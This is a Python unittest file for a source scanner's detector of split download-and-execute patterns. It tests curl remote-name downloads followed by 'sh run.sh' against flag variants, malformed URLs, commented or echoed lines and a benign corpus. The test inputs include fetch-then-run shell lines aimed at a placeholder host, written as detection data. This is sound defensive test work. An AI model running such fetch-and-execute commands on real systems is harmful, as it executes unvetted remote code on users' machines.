# SPDX-License-Identifier: Apache-2.0
"""G73 counterfactual only. No shell commands are run."""
import heapq
import re
import unittest
from pathlib import Path
from unittest.mock import patch

import bastionglass as bg

ROOT = Path(__file__).resolve().parents[1]
BASE = bg._SPLIT_DOWNLOAD_REMOTE_NAME_RE
REMOTE = "code.split_download_and_execute_remote_name_candidate"
EXPLICIT = "code.split_download_and_execute_candidate"
FORMS = ("-OJ", "--remote-name-all", "-O -L", "--remote-name --silent -L")
URL = "https://example.invalid/run.sh"
COMMAND = re.compile(
    r"^[ \t]*curl[ \t]+(?:(--remote-name-all)|-OJ|"
    r"(?:-O|--remote-name)(?:[ \t]+(?:-L|--silent))+)[ \t]+([^\r\n]+)", re.M)
TOKEN = re.compile(r"([^ \t\r\n]+)")
LITERAL = re.compile(r"[A-Za-z][A-Za-z0-9+.-]+://[A-Za-z0-9._/%-]+")


class Probe:
    def extra(self, text):
        for command in COMMAND.finditer(text):
            urls = list(TOKEN.finditer(text, *command.span(2)))
            if not command[1] and len(urls) != 1:
                continue
            if all(LITERAL.fullmatch(m[0]) for m in urls):
                for m in urls:
                    # Preserve absolute offsets and group(1) for both consumers.
                    yield m

    def finditer(self, text):
        return heapq.merge(BASE.finditer(text), self.extra(text), key=lambda m: m.start())


def rules(text):
    return [f["rule_id"] for f in bg.inspect_source(text.encode())["findings"]]


@patch.object(bg, "_SPLIT_DOWNLOAD_REMOTE_NAME_RE", Probe())
class RemoteStudy(unittest.TestCase):
    def test_g73_same_and_swapped(self):
        for form in FORMS:
            fetch = f"curl {form} {URL}\n"
            for target in ("run.sh", "other.sh"):
                run = f"sh {target}\n"
                same = target == "run.sh"
                self.assertEqual(rules(fetch + run), [REMOTE] if same else [])
                pairs = bg.correlate_cross_file_download_execute([fetch.encode(), run.encode()])
                self.assertEqual(bool(pairs["correlations"]), same)
            self.assertEqual(rules(fetch), [])
            self.assertEqual(rules("sh run.sh\n" + fetch), [])
            self.assertEqual(rules("echo '" + fetch.rstrip() + "'\nsh run.sh\n"), [])
            for prefix in ("echo ", "# "):
                self.assertEqual(rules(prefix + fetch + "sh run.sh\n"), [])
            self.assertEqual(rules(f"curl {form} -o local {URL}\nsh local\n"), [EXPLICIT])
        for target in ("first", "run.sh"):
            self.assertEqual(rules(f"curl --remote-name-all https://x/first {URL}\nsh {target}\n"), [REMOTE])

    def test_g73_malformed(self):
        for form in FORMS:
            for operand in ("", "https://x", "https://x/", "https://x/run%2esh",
                            "$URL", "https://$host/run.sh", "https://x/$name"):
                self.assertEqual(rules(f"curl {form} {operand}\nsh run.sh\n"), [])

    def test_g73_adoption_blockers(self):
        for form in FORMS:
            fetch = f"curl {form} {URL}\n"
            for example in ("echo 'sh run.sh here'\n", "# sh run.sh\n"):
                self.assertEqual(rules(fetch + example), [REMOTE])
                self.assertTrue(bg.correlate_cross_file_download_execute(
                    [fetch.encode(), example.encode()])["correlations"])
            self.assertEqual(rules("cat <<'END'\n" + fetch + "END\nsh run.sh\n"), [REMOTE])

    def test_g73_many_lines(self):
        for form in FORMS:
            for count in (512, 1024, 2048):
                text = f"curl {form} {URL}\n" * count
                self.assertLess(len(text) + 10, bg.MAX_FILE_BYTES)
                self.assertEqual(sum(1 for _ in Probe().extra(text)), count)
                self.assertEqual(rules(text), [])
                self.assertEqual(rules(text + "sh run.sh\n"), [REMOTE])

    def test_g73_frozen_and_benign(self):
        files = sorted((ROOT / "fixtures/benign").glob("b*"))
        self.assertEqual(len(files), 64)
        raw = [p.read_bytes() for p in files]

        def snapshot():
            return ([bg.evaluate_corpus(str(ROOT / "corpus" / f"v{i}"))["mismatches"]
                     for i in range(1, 21)], [bg.inspect_source(b)["findings"] for b in raw],
                    bg.correlate_cross_file_download_execute(raw)["correlations"])

        with patch.object(bg, "_SPLIT_DOWNLOAD_REMOTE_NAME_RE", BASE):
            original = snapshot()
        measured = snapshot()
        for version, (before, after) in enumerate(zip(original[0], measured[0]), 1):
            expected = list(before)
            if version >= 9:
                expected.append({"id": "n46-curl-remote-name-all",
                                 "expected": [], "actual": [REMOTE]})
            self.assertCountEqual(after, expected, f"v{version}")
        self.assertEqual(measured[1:], original[1:])
        self.assertEqual([p.name[:3] for p, findings in zip(files, original[1]) if findings], ["b04"])
        self.assertEqual(original[2], [])
